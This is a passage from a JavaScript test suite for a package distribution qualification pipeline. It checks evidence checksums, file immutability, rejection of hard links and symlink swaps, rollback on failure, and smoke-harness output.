      'final-artifact-manifest.json',
      'freeze-record.json',
      'post-freeze-attestation.json',
      'pre-freeze-checks.json',
      'SUMMARY.md',
      'audits/generated-evidence-leak-audit-completed-evidence.json',
      'audits/generated-evidence-leak-audit-final.json',
      'audits/generated-evidence-leak-audit-manifest.json',
    ];
    const passedLeakAudit = () => canonicalJson({
      schema: 'cdr3po.generated-evidence-leak-audit/1',
      status: 'passed',
      root,
      filesScanned: 1,
      bytesScanned: 10,
      aggregateSha256: 'b'.repeat(64),
      controlledDigestIndex: null,
      excludedPaths: [],
      excludedFiles: [],
      rules: ['credential-pattern', 'controlled-exact-digest', 'controlled-chunk-digest'],
      matches: [],
    });
    const identity = (relative) => ({ path: path.join(root, relative), ...measurement(path.join(root, relative)) });
    for (const relative of sidecarTargets) {
      if (relative === 'completed-evidence.json') continue;
      const file = path.join(root, relative);
      fs.mkdirSync(path.dirname(file), { recursive: true });
      if (relative.startsWith('audits/generated-evidence-leak-audit-')) {
        fs.writeFileSync(file, passedLeakAudit());
      } else {
        fs.writeFileSync(file, `${relative}\n`);
      }
    }
    const completedEvidence = buildCompletedEvidenceIdentity({
      root,
      candidateSha256,
      createdAt,
      artifacts: {
        binding: identity('candidate-binding.json'),
        evidenceInventory: identity('evidence-inventory.json'),
        finalArtifactManifest: identity('final-artifact-manifest.json'),
        finalGeneratedEvidenceLeakAudit: identity('audits/generated-evidence-leak-audit-final.json'),
        finalManifestLeakAudit: identity('audits/generated-evidence-leak-audit-manifest.json'),
        freezeRecord: identity('freeze-record.json'),
        postFreezeAttestation: identity('post-freeze-attestation.json'),
        reattestations: identity('candidate-reattestations.json'),
        report: identity('distribution-qualification-report.json'),
        summary: identity('SUMMARY.md'),
      },
      verifyArtifacts: false,
    });
    fs.writeFileSync(path.join(root, 'completed-evidence.json'), canonicalJson(completedEvidence));
    for (const relative of sidecarTargets) {
      const file = path.join(root, relative);
      fs.writeFileSync(`${file}.sha256`, `${measurement(file).sha256}  ${path.basename(file)}\n`);
    }
    const sidecars = Object.fromEntries(sidecarTargets.map((relative) => [
      relative.replaceAll('/', '__').replace(/[^A-Za-z0-9_.-]/gu, '_'),
      identity(`${relative}.sha256`),
    ]));
    const buildEnvelope = (overrides = {}) => buildTerminalEvidenceEnvelope({
      root,
      candidateSha256,
      createdAt,
      completionCore: identity('completed-evidence.json'),
      freeze: {
        evidenceInventory: identity('evidence-inventory.json'),
        finalArtifactManifest: identity('final-artifact-manifest.json'),
        freezeRecord: identity('freeze-record.json'),
        postFreezeAttestation: identity('post-freeze-attestation.json'),
      },
      terminalLeakAudits: {
        completedEvidence: identity('audits/generated-evidence-leak-audit-completed-evidence.json'),
        finalArtifacts: identity('audits/generated-evidence-leak-audit-final.json'),
        finalManifest: identity('audits/generated-evidence-leak-audit-manifest.json'),
      },
      checksumSidecars: sidecars,
      ...overrides,
    });

    // Writable terminal artifacts are rejected by default.
    assert.throws(() => buildEnvelope(), /must be immutable \(0444\)/);
    makeImmutableTree(root);

    const envelope = buildEnvelope();
    validateTerminalEvidenceEnvelope(envelope, root);
    assert.equal(envelope.status, 'DISTRIBUTION_QUALIFIED_CONTROLLED_PUBLICATION_BLOCKED');

    // Hard-linked terminal artifacts (nlink > 1) are rejected even when mode is 0444.
    const hardLinkAlias = path.join(path.dirname(root), `${path.basename(root)}-hardlink`);
    fs.linkSync(path.join(root, 'freeze-record.json'), hardLinkAlias);
    try {
      assert.throws(() => validateTerminalEvidenceEnvelope(envelope, root), /must have one link/);
    } finally {
      fs.unlinkSync(hardLinkAlias);
    }

    const freezeChecksum = path.join(root, 'freeze-record.json.sha256');
    const checksumAlias = path.join(root, 'same-checksum-bytes');
    fs.chmodSync(root, 0o700);
    fs.renameSync(freezeChecksum, checksumAlias);
    fs.symlinkSync(checksumAlias, freezeChecksum);
    assert.throws(() => validateTerminalEvidenceEnvelope(envelope, root), /ELOOP/u);
    fs.unlinkSync(freezeChecksum);
    fs.renameSync(checksumAlias, freezeChecksum);
    makeTestTreeWritable(root);

    const freezeChecksumOriginal = fs.readFileSync(freezeChecksum);
    fs.appendFileSync(freezeChecksum, 'drift\n');
    makeImmutableTree(root);
    assert.throws(
      () => validateTerminalEvidenceEnvelope(envelope, root),
      /terminal checksum sidecar freeze-record\.json identity drift/,
    );
    const drifted = buildEnvelope({
      checksumSidecars: {
        ...sidecars,
        'freeze-record.json': identity('freeze-record.json.sha256'),
      },
      verifyArtifacts: false,
    });
    assert.throws(
      () => validateTerminalEvidenceEnvelope(drifted, root),
      /terminal checksum sidecar content drift: freeze-record\.json\.sha256/,
    );
    makeTestTreeWritable(root);
    fs.writeFileSync(freezeChecksum, freezeChecksumOriginal);

    const preFreezeChecksum = path.join(root, 'pre-freeze-checks.json.sha256');
    const preFreezeOriginal = fs.readFileSync(preFreezeChecksum);
    fs.appendFileSync(preFreezeChecksum, 'drift\n');
    makeImmutableTree(root);
    assert.throws(
      () => validateTerminalEvidenceEnvelope(envelope, root),
      /terminal checksum sidecar pre-freeze-checks\.json identity drift/,
    );
    makeTestTreeWritable(root);
    fs.writeFileSync(preFreezeChecksum, preFreezeOriginal);
    makeImmutableTree(root);
    const missingPreFreeze = { ...sidecars };
    delete missingPreFreeze['pre-freeze-checks.json'];
    assert.throws(
      () => buildEnvelope({ checksumSidecars: missingPreFreeze }),
      /terminal checksum-sidecar identity set drift/,
    );
  } finally {
    removeFinalCandidateFixture(root);
  }
});

test('distribution options require explicit immutable inputs and reject unsupported arguments', () => {
  const root = path.join(CONTROLLED_ROOT, 'distribution-options');
  const values = {
    candidate: path.join(root, 'candidate.tgz'),
    candidate_receipt: path.join(root, 'candidate-receipt.json'),
    stage_receipt: path.join(root, 'stage-receipt.json'),
    actual_pack_json: path.join(root, 'actual-pack.json'),
    qualification_contract: path.join(root, 'qualification-contract.json'),
    preparation_receipt: path.join(root, 'preparation-receipt.json'),
    qualification_report: path.join(root, 'qualification-report.json'),
    qualification_summary: path.join(root, 'SUMMARY.md'),
    evidence_root: path.join(root, 'evidence'),
    query_root: path.join(root, 'queries'),
    controlled_digest_index: path.join(root, 'controlled-digests.json'),
    controlled_digest_index_sha256: 'a'.repeat(64),
  };
  const argv = Object.entries(values).flatMap(([key, value]) => [`--${key.replaceAll('_', '-')}`, value]);
  assert.deepEqual(distributionQualificationOptions(argv), values);
  assert.throws(
    () => distributionQualificationOptions(argv.slice(0, -2)),
    /--controlled-digest-index-sha256 is required/,
  );
  for (const invalid of ['abc', 'A'.repeat(64), 'g'.repeat(64)]) {
    assert.throws(() => distributionQualificationOptions([...argv.slice(0, -1), invalid]), /SHA-256/i);
  }
  assert.throws(
    () => distributionQualificationOptions([...argv, '--unexpected', 'value']),
    /unsupported distribution option/,
  );
});

test('distribution execution uses absolute pinned entry points and dedicated browser tools', () => {
  const contract = distributionExecutionContract('/data/tmp/opencode/dq-evidence');

  assert.ok(path.isAbsolute(contract.executables.node));
  assert.ok(path.isAbsolute(contract.executables.npmCli));
  assert.ok(path.isAbsolute(contract.executables.tscCli));
  assert.ok(path.isAbsolute(contract.executables.bun));
  assert.ok(path.isAbsolute(contract.browser.node));
  assert.ok(path.isAbsolute(contract.browser.npmCli));
  assert.ok(path.isAbsolute(contract.browser.python));
  assert.equal(contract.environment.PATH, undefined);
  assert.equal(contract.environment.CONDA_PREFIX, undefined);
  assert.equal(contract.commands.npmInstall[0], contract.executables.node);
  assert.equal(contract.commands.npmInstall[1], contract.executables.npmCli);
  assert.equal(contract.commands.typeCheck[0], contract.executables.node);
  assert.equal(contract.commands.typeCheck[1], contract.executables.tscCli);
  assert.equal(contract.commands.browserInstall[0], contract.browser.node);
  assert.equal(contract.commands.browserInstall[1], contract.browser.npmCli);
  assert.equal(contract.commands.browserBuild[0], contract.browser.node);
  assert.match(contract.commands.browserBuild[1], /node_modules\/vite\/bin\/vite\.js$/u);
});

test('Bun consumer execution disables runtime auto-install', async () => {
  const fixture = createFinalCandidateFixture();
  try {
    const run = createDistributionRunFixture(fixture, 'bun-no-auto-install');
    let observed = false;
    await assert.rejects(
      runDistributionQualification(run.options, {
        commandNow: monotonicNow(),
        makeImmutableTree() {
          throw new Error('stop after Bun command verification');
        },
        now: monotonicNow(),
        runBrowser: markedBrowserStub(),
        runProcess: markInjectedTestRunner((command, args, options) => {
          if (options.label === 'bun installed consumer checks') {
            observed = true;
            assert.equal(command, path.resolve('.pixi/envs/default/bin/bun'));
            assert.equal(args[0], '--no-install');
          }
          return injectedProcessStub(command, args, options);
        }),
      }),
      /stop after Bun command verification/,
    );
    assert.equal(observed, true);
  } finally {
    removeFinalCandidateFixture(fixture.root);
  }
});

test('distribution re-attests the sealed candidate before the next consumer check', async () => {
  const fixture = createFinalCandidateFixture();
  try {
    const run = createDistributionRunFixture(fixture, 'candidate-precheck');
    const labels = [];
    await assert.rejects(runDistributionQualification(run.options, {
      commandNow: monotonicNow(),
      now: monotonicNow(),
      runBrowser: markedBrowserStub(),
      runProcess: markInjectedTestRunner((command, args, options) => {
        labels.push(options.label);
        const result = injectedProcessStub(command, args, options);
        if (options.label === 'npm installed type check') {
          const original = fs.readFileSync(fixture.candidatePath);
          original[original.length - 1] ^= 1;
          fs.chmodSync(fixture.candidatePath, 0o600);
          fs.writeFileSync(fixture.candidatePath, original);
          fs.chmodSync(fixture.candidatePath, 0o444);
        }
        return result;
      }),
    }), /npm installed consumer checks: candidate SHA-256 drift/);
    assert.equal(labels.at(-1), 'npm installed type check');
    assert.equal(fs.existsSync(run.evidenceRoot), false);
  } finally {
    removeFinalCandidateFixture(fixture.root);
  }
});

test('distribution rejects unmarked injected runners', async () => {
  const fixture = createFinalCandidateFixture();
  try {
    const run = createDistributionRunFixture(fixture, 'unmarked-runner');
    function unmarkedProcessStub(command, args, options) {
      return injectedProcessStub(command, args, options);
    }
    await assert.rejects(
      runDistributionQualification(run.options, { runProcess: unmarkedProcessStub }),
      /injected process runner must be explicitly marked for tests/,
    );
  } finally {
    removeFinalCandidateFixture(fixture.root);
  }
});

test('browser contract rejects a Chrome version without an explicit executable path', () => {
  const fixture = createFinalCandidateFixture();
  try {
    updateFixtureChromeIdentity(fixture, 'Google Chrome 156.0.8078.47');
    assert.throws(
      () => verifyFinalCandidateBinding(fixture),
      /candidate Chrome identity must include an absolute executable path/,
    );
    updateFixtureChromeIdentity(
      fixture,
      'Google Chrome 156.0.8078.47 /opt/google/chrome/chrome',
    );
    const binding = verifyFinalCandidateBinding(fixture);
    const contract = browserCandidateContract(binding);
    assert.equal(contract.toolchain.chromePath, '/opt/google/chrome/chrome');
    assert.equal(contract.toolchain.chromeVersion, 'Google Chrome 156.0.8078.47');
  } finally {
    removeFinalCandidateFixture(fixture.root);
  }
});

function updateFixtureChromeIdentity(fixture, identity) {
  const receipt = JSON.parse(fs.readFileSync(fixture.candidateReceiptPath, 'utf8'));
  receipt.toolchain.chrome = identity;
  writeCanonicalJson(fixture.candidateReceiptPath, receipt);
  const report = JSON.parse(fs.readFileSync(fixture.qualificationReportPath, 'utf8'));
  report.tooling.chrome = identity;
  writeCanonicalJson(fixture.qualificationReportPath, report);
  refreshBindingInputIdentities(fixture);
}

function refreshBindingInputIdentities(fixture) {
  const contract = JSON.parse(fs.readFileSync(fixture.qualificationContractPath, 'utf8'));
  contract.candidate.actual_pack = measurement(fixture.actualPackJsonPath);
  contract.candidate.receipt = measurement(fixture.candidateReceiptPath);
  contract.candidate.stage_receipt = measurement(fixture.stageReceiptPath);
  writeCanonicalJson(fixture.qualificationContractPath, contract);
  const preparation = JSON.parse(fs.readFileSync(fixture.preparationReceiptPath, 'utf8'));
  preparation.candidate.actual_pack = {
    path: fixture.actualPackJsonPath,
    ...measurement(fixture.actualPackJsonPath),
  };
  preparation.candidate.receipt = {
    path: fixture.candidateReceiptPath,
    ...measurement(fixture.candidateReceiptPath),
  };
  preparation.candidate.stage_receipt = {
    path: fixture.stageReceiptPath,
    ...measurement(fixture.stageReceiptPath),
  };
  preparation.candidate.pack_claim = contract.candidate.pack_claim;
  preparation.contract = {
    path: fixture.qualificationContractPath,
    ...measurement(fixture.qualificationContractPath),
  };
  writeCanonicalJson(fixture.preparationReceiptPath, preparation);
  const report = JSON.parse(fs.readFileSync(fixture.qualificationReportPath, 'utf8'));
  report.candidate.actual_pack = measurement(fixture.actualPackJsonPath);
  report.candidate.receipt = measurement(fixture.candidateReceiptPath);
  report.candidate.stage_receipt = measurement(fixture.stageReceiptPath);
  report.contract = measurement(fixture.qualificationContractPath);
  report.preparation_receipt = measurement(fixture.preparationReceiptPath);
  writeCanonicalJson(fixture.qualificationReportPath, report);
  writeFixtureQualificationSummary(fixture, report);
}

function writeFixtureQualificationSummary(fixture, report) {
  fs.writeFileSync(
    fixture.qualificationSummaryPath,
    [
      '# cdr3po exact-candidate qualification',
      report.candidate.artifact.sha256,
      measurement(fixture.qualificationReportPath).sha256,
      measurement(fixture.qualificationContractPath).sha256,
      measurement(fixture.preparationReceiptPath).sha256,
      report.build_receipt.sha256,
      report.source.commit,
      report.source.tree,
      report.lineage.accepted_sources.runtime_limits.commit,
      report.lineage.accepted_sources.runtime_limits.tree,
      report.lineage.accepted_sources.iupac_query_preparation.commit,
      report.lineage.accepted_sources.iupac_query_preparation.tree,
      report.lineage.handoff.policy,
      PUBLICATION_STATUS,
      'Publication authorized: **no**.',
      'Redistribution authorized: **no**.',
      '',
    ].join('\n'),
  );
}

test('distribution orchestration preflights query directories and publishes nothing on failure', async () => {
  const fixture = createFinalCandidateFixture();
  try {
    const { options, evidenceRoot, storageRoot } = createDistributionRunFixture(fixture, 'preflight');
    await assert.rejects(runDistributionQualification({ ...options, query_root: path.join(storageRoot, 'missing') }, {
      now: monotonicNow(),
      runProcess: markInjectedTestRunner(() => assert.fail('query preflight must run before commands')),
    }), /missing\/human-igh\.fa/);
    await assert.rejects(
      runDistributionQualification(options, {
        now: () => new Date('2026-11-28T12:00:00Z'),
        runProcess: markInjectedTestRunner(function failingProcessStub() {
          return { status: 1, stdout: Buffer.alloc(0), stderr: Buffer.alloc(0) };
        }),
      }),
      /npm lock bootstrap exited 1/,
    );
    assert.equal(fs.existsSync(evidenceRoot), false);
    assert.equal(
      fs.readdirSync(storageRoot).some((entry) => entry.startsWith(`.${path.basename(evidenceRoot)}.staging-`)),
      false,
    );
  } finally {
    removeFinalCandidateFixture(fixture.root);
  }
});

test('installed consumer failure emits only its phase, never package exception text', () => {
  const root = fs.mkdtempSync(path.join(CONTROLLED_ROOT, 'cdr3po-smoke-diagnostic-'));
  try {
    const harness = path.join(root, 'smoke-installed-consumer.mjs');
    fs.copyFileSync(path.resolve('scripts/smoke-installed-consumer.mjs'), harness);
    const installed = path.join(root, 'node_modules/@axonflux/cdr3po-wasm');
    fs.mkdirSync(installed, { recursive: true });
    fs.writeFileSync(path.join(installed, 'package.json'), '{"type":"module","exports":"./index.js"}');
    fs.writeFileSync(path.join(installed, 'index.js'), 'throw new Error("fixture-private-payload");\n');
    const result = spawnSync(process.execPath, [harness, 'npm', root, root], {
      cwd: root, encoding: 'utf8', timeout: 5000,
    });
    assert.equal(result.status, 1);
    assert.equal(result.stdout, '');
    assert.equal(result.stderr, 'installed consumer checks failed: package-import\n');
  } finally {
    fs.rmSync(root, { recursive: true, force: true });
  }
});

test('installed consumer passes custom Direct and Worker smoke before requiring controlled profile inputs', (t) => {
  const root = fs.mkdtempSync(path.join(tmpdir(), 'cdr3po-smoke-custom-'));
  try {
    const harness = path.join(root, 'smoke-installed-consumer.mjs');
    const installed = path.join(root, 'node_modules/@axonflux/cdr3po-wasm');
    const inputs = path.join(root, 'inputs');
    fs.mkdirSync(installed, { recursive: true });
    fs.mkdirSync(path.join(inputs, 'queries'), { recursive: true });
    fs.mkdirSync(path.join(installed, 'references'));
    fs.copyFileSync('scripts/smoke-installed-consumer.mjs', harness);
    fs.copyFileSync('package.json', path.join(installed, 'package.json'));
    fs.cpSync('npm/dist', path.join(installed, 'npm/dist'), { recursive: true });
    fs.copyFileSync('tests/fixtures/trust4_port_toy.fa', path.join(inputs, 'fixture.fa'));
    fs.copyFileSync('qualification/candidate/worker-node-host.mjs', path.join(inputs, 'worker-node-host.mjs'));
    for (const name of ['human', 'mouse']) {
      fs.writeFileSync(path.join(inputs, 'queries', `${name}-igh.fa`), 'synthetic query input\n');
    }
    fs.writeFileSync(path.join(installed, 'references/human-bcr@1.fa.gz'), 'synthetic mismatched asset\n');
    const run = (runtime, executable, flags) => {
      const result = spawnSync(executable, [...flags, harness, runtime, root, inputs], {
        cwd: root, encoding: 'utf8', timeout: 30_000,
      });
      assert.ifError(result.error);
      assert.equal(result.status, 1, `${runtime}: ${result.signal ?? ''}`);
      assert.equal(result.stdout, '', runtime);
      assert.equal(result.stderr, 'installed consumer checks failed: profile-checks\n', runtime);
    };
    run('npm', process.execPath, []);
    const bun = path.resolve('.pixi/envs/default/bin/bun');
    if (fs.existsSync(bun)) {
      run('bun', bun, ['--no-install']);
    } else {
      t.diagnostic('Bun smoke requires the provisioned Pixi environment');
    }
  } finally {
    removeFinalCandidateFixture(root);
  }
});

test('installed consumer stdout retains typed Worker query failures', () => {
  const root = fs.mkdtempSync(path.join(tmpdir(), 'cdr3po-smoke-output-'));
  try {
    const harness = path.join(root, 'smoke-installed-consumer.mjs');
    const installed = path.join(root, 'node_modules/@axonflux/cdr3po-wasm');
    const inputs = path.join(root, 'inputs');
    fs.mkdirSync(path.join(installed, 'references'), { recursive: true });
    fs.mkdirSync(path.join(inputs, 'queries'), { recursive: true });
    fs.copyFileSync('package.json', path.join(installed, 'package.json'));
    fs.cpSync('npm/dist', path.join(installed, 'npm/dist'), { recursive: true });
    fs.copyFileSync('tests/fixtures/trust4_port_toy.fa', path.join(inputs, 'fixture.fa'));
    fs.copyFileSync('qualification/candidate/worker-node-host.mjs', path.join(inputs, 'worker-node-host.mjs'));
    for (const organism of ['human', 'mouse']) {
      fs.writeFileSync(path.join(inputs, 'queries', `${organism}-igh.fa`), 'synthetic query input\n');
    }
    fs.writeFileSync(path.join(installed, 'references/human-bcr@1.fa.gz'), 'synthetic mismatched asset\n');

    // Omit only the controlled profile loop from this fixture copy. The real
    // custom Direct/Worker checks, cleanup and JSON writer still execute.
    const source = fs.readFileSync('scripts/smoke-installed-consumer.mjs', 'utf8');
    const profiles = /(?<=const exactProfiles = \[\];\n)for \(const descriptor of \[[\s\S]+?(?=\nawait Promise\.all\(workerTerminationPromises\);)/u;
    assert.match(source, profiles);
    fs.writeFileSync(harness, source.replace(profiles, ''));
    const result = spawnSync(process.execPath, [harness, 'npm', root, inputs], { cwd: root, encoding: 'utf8', timeout: 30_000 });
    assert.ifError(result.error);
    assert.equal(result.status, 0, result.stderr);
    assert.equal(result.stderr, '');
    const evidence = JSON.parse(result.stdout);
    assert.equal(evidence.worker.queryFailure?.code, 'QUERY_REQUIRED');
    assert.equal(evidence.cleanup.complete, true);
    assert.deepEqual(evidence.exactProfiles, []);
  } finally {
    removeFinalCandidateFixture(root);
  }
});

test('distribution rollback removes a candidate copied before a later freeze failure', async () => {
  const fixture = createFinalCandidateFixture();
  try {
    const run = createDistributionRunFixture(fixture, 'freeze-rollback');
    const copiedCandidatePath = path.join(run.storageRoot, 'candidate', measurement(fixture.candidatePath).sha256,
      path.basename(fixture.candidatePath));
    await assert.rejects(
      runDistributionQualification(run.options, {
        commandNow: monotonicNow(),
        now: monotonicNow(),
        runBrowser: markedBrowserStub(),
        runProcess: markedProcessStub(),
        promoteEvidence() {
          assert.equal(fs.statSync(path.dirname(copiedCandidatePath)).mode & 0o7777, 0o555);
          assert.equal(fs.statSync(copiedCandidatePath).mode & 0o7777, 0o444);
          throw new Error('injected evidence promotion failure');
        },
      }),
      /injected evidence promotion failure/,
    );
    assert.equal(fs.existsSync(run.evidenceRoot), false);
    assert.equal(fs.existsSync(copiedCandidatePath), false);
    assert.equal(fs.existsSync(path.join(run.storageRoot, 'candidate')), false);
  } finally {
    removeFinalCandidateFixture(fixture.root);
  }
});

test('stored-candidate rollback removes the owned directory without following a substituted symlink', async () => {
  const fixture = createFinalCandidateFixture();
  let run;
  let displacedCandidateRoot;
  try {
    run = createDistributionRunFixture(fixture, 'candidate-rollback-symlink-swap');
    const outside = path.join(fixture.root, 'outside-candidate-rollback');
    fs.mkdirSync(outside);
    fs.writeFileSync(path.join(outside, 'sentinel'), 'outside\n');
    await assert.rejects(
      runDistributionQualification(run.options, {
        commandNow: monotonicNow(),
        now: monotonicNow(),
        runBrowser: markedBrowserStub(),
        runProcess: markedProcessStub(),
        promoteEvidence() {
          const candidateRoot = path.join(run.storageRoot, 'candidate', measurement(fixture.candidatePath).sha256);
          displacedCandidateRoot = `${candidateRoot}.original`;
          fs.chmodSync(candidateRoot, 0o700);
          fs.renameSync(candidateRoot, displacedCandidateRoot);
          fs.symlinkSync(outside, candidateRoot, 'dir');
          throw new Error('injected candidate rollback swap');
        },
      }),
      /injected candidate rollback swap/,
    );
    assert.equal(fs.readFileSync(path.join(outside, 'sentinel'), 'utf8'), 'outside\n');
    assert.equal(fs.existsSync(displacedCandidateRoot), false);
    assert.equal(fs.lstatSync(path.join(run.storageRoot, 'candidate', measurement(fixture.candidatePath).sha256)).isSymbolicLink(), true);
  } finally {
    if (run) {
      const candidateRoot = path.join(run.storageRoot, 'candidate', measurement(fixture.candidatePath).sha256);
      if (fs.existsSync(candidateRoot) && fs.lstatSync(candidateRoot).isSymbolicLink()) fs.unlinkSync(candidateRoot);
    }
    if (displacedCandidateRoot && fs.existsSync(displacedCandidateRoot)) {
      makeTestTreeWritable(displacedCandidateRoot);
      fs.rmSync(displacedCandidateRoot, { force: true, recursive: true });
    }
    makeTestTreeWritable(fixture.root);
    removeFinalCandidateFixture(fixture.root);
  }
});

test('distribution rollback rejects an evidence directory swapped for a symlink', async () => {
  const fixture = createFinalCandidateFixture();
  let run;
  let displacedEvidence;
  try {
    run = createDistributionRunFixture(fixture, 'evidence-rollback-symlink-swap');
    const outside = path.join(fixture.root, 'outside-evidence-rollback');
    fs.mkdirSync(outside);
    fs.writeFileSync(path.join(outside, 'sentinel'), 'outside\n');
    await assert.rejects(
      runDistributionQualification(run.options, {
        commandNow: monotonicNow(),
        now: monotonicNow(),
        runBrowser: markedBrowserStub(),
        runProcess: markedProcessStub(),
        makeImmutableTree(stagingRoot) {
          displacedEvidence = `${stagingRoot}.original`;
          fs.renameSync(stagingRoot, displacedEvidence);
          fs.symlinkSync(outside, stagingRoot, 'dir');
          throw new Error('injected evidence-directory swap');
        },
      }),
      /injected evidence-directory swap/,
    );
    assert.equal(fs.readFileSync(path.join(outside, 'sentinel'), 'utf8'), 'outside\n');
    assert.equal(fs.existsSync(displacedEvidence), false);
    assert.equal(fs.existsSync(run.evidenceRoot), false);
  } finally {
    if (run && fs.existsSync(run.evidenceRoot) && fs.lstatSync(run.evidenceRoot).isSymbolicLink()) {
      fs.unlinkSync(run.evidenceRoot);
    }
    if (displacedEvidence && fs.existsSync(displacedEvidence)) {
      makeTestTreeWritable(displacedEvidence);
      fs.rmSync(displacedEvidence, { force: true, recursive: true });
    }
    makeTestTreeWritable(fixture.root);
    removeFinalCandidateFixture(fixture.root);
  }
});

test('distribution freeze rejects a stored candidate that is not immutable', async () => {
  const fixture = createFinalCandidateFixture();
  try {
    const run = createDistributionRunFixture(fixture, 'candidate-mode');
    const copiedCandidatePath = path.join(run.storageRoot, 'candidate', measurement(fixture.candidatePath).sha256,
      path.basename(fixture.candidatePath));
    await assert.rejects(
      runDistributionQualification(run.options, {
        commandNow: monotonicNow(),
        makeImmutableTree() {
          fs.chmodSync(copiedCandidatePath, 0o600);
        },
        now: monotonicNow(),
        runBrowser: markedBrowserStub(),
        runProcess: markedProcessStub(),
      }),
      /stored candidate immutable mode drift/,
    );
    assert.equal(fs.existsSync(run.evidenceRoot), false);
    assert.equal(fs.existsSync(copiedCandidatePath), false);
  } finally {
    removeFinalCandidateFixture(fixture.root);
  }
});

test('distribution post-promotion verification uses final evidence paths', async () => {
  const fixture = createFinalCandidateFixture();
  try {
    const run = createDistributionRunFixture(fixture, 'promotion-paths');
    let observed;
    await assert.rejects(
      runDistributionQualification(run.options, {
        commandNow: monotonicNow(),
        now: monotonicNow(),
        runBrowser: markedBrowserStub(),
        runProcess: markedProcessStub(),
        verifyPublishedEvidence(value) {
          observed = value;
          assert.equal(fs.statSync(run.evidenceRoot).mode & 0o777, 0o555);
          assert.equal(
            fs.statSync(path.join(run.evidenceRoot, 'terminal-evidence-envelope.json')).mode & 0o777,
            0o444,
          );
          assert.ok(value.reportIdentity.path.startsWith(`${run.evidenceRoot}${path.sep}`));
          assert.ok(value.summaryIdentity.path.startsWith(`${run.evidenceRoot}${path.sep}`));
          assert.equal(value.evidenceInventory.root, run.evidenceRoot);
          const serializedInventory = JSON.parse(
            fs.readFileSync(path.join(run.evidenceRoot, 'evidence-inventory.json'), 'utf8'),
          );
          const serializedFreeze = JSON.parse(
            fs.readFileSync(path.join(run.evidenceRoot, 'freeze-record.json'), 'utf8'),
          );
          const serializedPostFreeze = JSON.parse(
            fs.readFileSync(path.join(run.evidenceRoot, 'post-freeze-attestation.json'), 'utf8'),
          );
          const serializedReport = JSON.parse(
            fs.readFileSync(path.join(run.evidenceRoot, 'distribution-qualification-report.json'), 'utf8'),
          );
          const serializedBinding = JSON.parse(
            fs.readFileSync(path.join(run.evidenceRoot, 'candidate-binding.json'), 'utf8'),
          );
          const stagingRoot = path.join(
            path.dirname(run.evidenceRoot),
            `.${path.basename(run.evidenceRoot)}.staging-${process.pid}`,
          );
          assert.deepEqual(serializedBinding, value.publishedBinding);
          for (const file of listRelativeFiles(run.evidenceRoot)) {
            const absolute = path.join(run.evidenceRoot, file);
            const bytes = fs.readFileSync(absolute);
            if (bytes.includes(0)) continue;
            assert.equal(
              bytes.toString('utf8').includes(stagingRoot),
              false,
              `published evidence retained staging path: ${file}`,
            );
          }
          for (const filename of [
            'candidate-binding.json',
            'distribution-qualification-report.json',
            'SUMMARY.md',
            'evidence-inventory.json',
            'freeze-record.json',
            'post-freeze-attestation.json',
            'pre-freeze-checks.json',
            'completed-evidence.json',
            'terminal-evidence-envelope.json',
          ]) {
            const file = path.join(run.evidenceRoot, filename);
            assert.equal(
              fs.readFileSync(`${file}.sha256`, 'utf8'),
              `${measurement(file).sha256}  ${filename}\n`,
            );
          }
          assert.equal(serializedInventory.root, run.evidenceRoot);
          assert.equal(serializedFreeze.evidenceInventory.root, run.evidenceRoot);
          assert.equal(
            serializedPostFreeze.freezeRecord.path,
            path.join(run.evidenceRoot, 'freeze-record.json'),
          );
          const serializedCompletedEvidence = JSON.parse(
            fs.readFileSync(path.join(run.evidenceRoot, 'completed-evidence.json'), 'utf8'),
          );
          assert.equal(serializedCompletedEvidence.schema, 'cdr3po.distribution-completed-evidence/1');
          assert.equal(
            serializedCompletedEvidence.artifacts.report.sha256,
            measurement(path.join(run.evidenceRoot, 'distribution-qualification-report.json')).sha256,
          );
          const serializedTerminalEvidence = JSON.parse(
            fs.readFileSync(path.join(run.evidenceRoot, 'terminal-evidence-envelope.json'), 'utf8'),
          );
          assert.equal(
            serializedTerminalEvidence.schema,
            'cdr3po.distribution-terminal-evidence-envelope/1',
          );
          assert.equal(
            serializedTerminalEvidence.completionCore.sha256,
            measurement(path.join(run.evidenceRoot, 'completed-evidence.json')).sha256,
          );
          assert.equal(
            serializedTerminalEvidence.checksumSidecars['freeze-record.json'].sha256,
            measurement(path.join(run.evidenceRoot, 'freeze-record.json.sha256')).sha256,
          );
          assert.equal(
            serializedTerminalEvidence.checksumSidecars['pre-freeze-checks.json'].sha256,
            measurement(path.join(run.evidenceRoot, 'pre-freeze-checks.json.sha256')).sha256,
          );
          assert.equal(
            serializedReport.metadataAndRightsAudit.cargo.manifest.path,
            '<repository>/Cargo.toml',
          );
          const preflightNoUpload = JSON.parse(
            fs.readFileSync(path.join(run.evidenceRoot, 'audits/preflight-no-upload-audit.json'), 'utf8'),
          );
          assert.ok(
            preflightNoUpload.configurations.every((entry) => entry.path.startsWith('<repository>/')),
            'preflight no-upload audit should redact repository paths',
          );
          for (const requiredGate of [
            'qualification/controlled-files.mjs',
            'qualification/distribution/stored-candidate.mjs',
            'qualification/candidate/sealed-pack.mjs',
            'qualification/candidate/pack-provenance.mjs',
            'qualification/candidate/source-build.mjs',
            'qualification/candidate/subprocess.mjs',
            'scripts/browser-validation-lib.mjs',
            'scripts/browser-build-contract.mjs',
            'scripts/setup-browser-example.mjs',
            'scripts/serve-browser-example.mjs',
            'tests/browser_example_playwright.py',
          ]) {
            assert.ok(
              serializedReport.toolchains.gateSources[requiredGate]?.sha256?.length === 64,
              `gateSources is missing ${requiredGate}`,
            );
          }
          assert.equal(
            serializedFreeze.reattestations.path,
            path.join(run.evidenceRoot, 'candidate-reattestations.json'),
          );
          assert.equal(
            serializedReport.storageFreeze.recordPath,
            path.join(run.evidenceRoot, 'freeze-record.json'),
          );
          assert.equal(
            serializedReport.storageFreeze.postFreezeAttestationPath,
            path.join(run.evidenceRoot, 'post-freeze-attestation.json'),
          );
          assert.ok(
            serializedReport.commands.every(
              (command) => !['/usr/bin/bwrap', '/usr/bin/strace'].includes(command.argv[0]),
            ),
            'confinement executable identity must not recursively execute confinement tools',
          );
          assert.equal(fs.existsSync(value.reportIdentity.path), true);
          assert.equal(fs.existsSync(value.summaryIdentity.path), true);
          assert.equal(fs.statSync(value.storedCandidate.path).mode & 0o777, 0o444);
          throw new Error('stop after published-path verification');
        },
      }),
      /stop after published-path verification/,
    );
    assert.ok(observed);
    assert.equal(fs.existsSync(run.evidenceRoot), false);
    assert.equal(fs.existsSync(path.join(run.storageRoot, 'candidate')), false);
  } finally {
